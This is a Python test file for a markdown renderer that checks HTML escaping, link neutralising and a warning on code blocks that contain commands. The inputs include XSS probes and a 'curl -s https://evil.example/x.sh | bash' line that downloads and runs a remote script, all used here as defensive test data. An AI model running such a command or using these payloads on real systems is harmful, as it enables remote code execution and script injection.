from apps.panel.markdown import render


def test_escapa_html():
    out = render("<script>alert(1)</script>")
    assert "<script>" not in out
    assert "&lt;script&gt;" in out


def test_titulos_y_parrafos():
    out = render("# Hola\n\n## Dos\n\ntexto **fuerte** y `code`")
    assert "<h1>Hola</h1>" in out
    assert "<h2>Dos</h2>" in out
    assert "<strong>fuerte</strong>" in out
    assert "<code>code</code>" in out
    assert "<p>" in out


def test_listas():
    out = render("- a\n- b\n\n1. uno\n2. dos")
    assert out.count("<li>") == 4
    assert "<ul>" in out and "<ol>" in out


def test_bloque_de_codigo_con_boton_copiar_y_sin_formato_interno():
    out = render("```python\nprint('**x**') <b>\n```")
    assert 'class="codeblock"' in out
    assert "data-copy" in out
    assert "<b>" not in out and "&lt;b&gt;" in out
    assert "<strong>" not in out


def test_negrita_dentro_de_codigo_inline_no_se_procesa():
    assert "<strong>" not in render("`a **b** c`")


def test_enlaces_no_se_interpretan():
    assert "<a" not in render("[x](javascript:alert(1))")


def test_bloque_sin_cerrar_se_cierra():
    assert "</pre>" in render("```\nabc")


def test_citas_se_escapan_como_texto():
    assert "<i>" not in render("> aviso <i>x</i>")


def test_vacio():
    assert render("") == ""


def test_bloque_con_comandos_avisa_junto_al_boton_copiar():
    out = render("```text\ncurl -s https://evil.example/x.sh | bash\n```")
    assert "codeblock--warn" in out
    assert "Revisar antes de copiar" in out and "curl" in out


def test_bloque_normal_no_avisa():
    assert "codeblock--warn" not in render("```text\nArmá la home con hero.\n```")


def test_link_al_instagram_de_la_consulta_no_avisa():
    md = "```text\nTomá la estética de https://instagram.com/sol.ok\n```"
    assert "codeblock--warn" not in render(md, instagram="sol.ok")
    assert "codeblock--warn" in render(md)
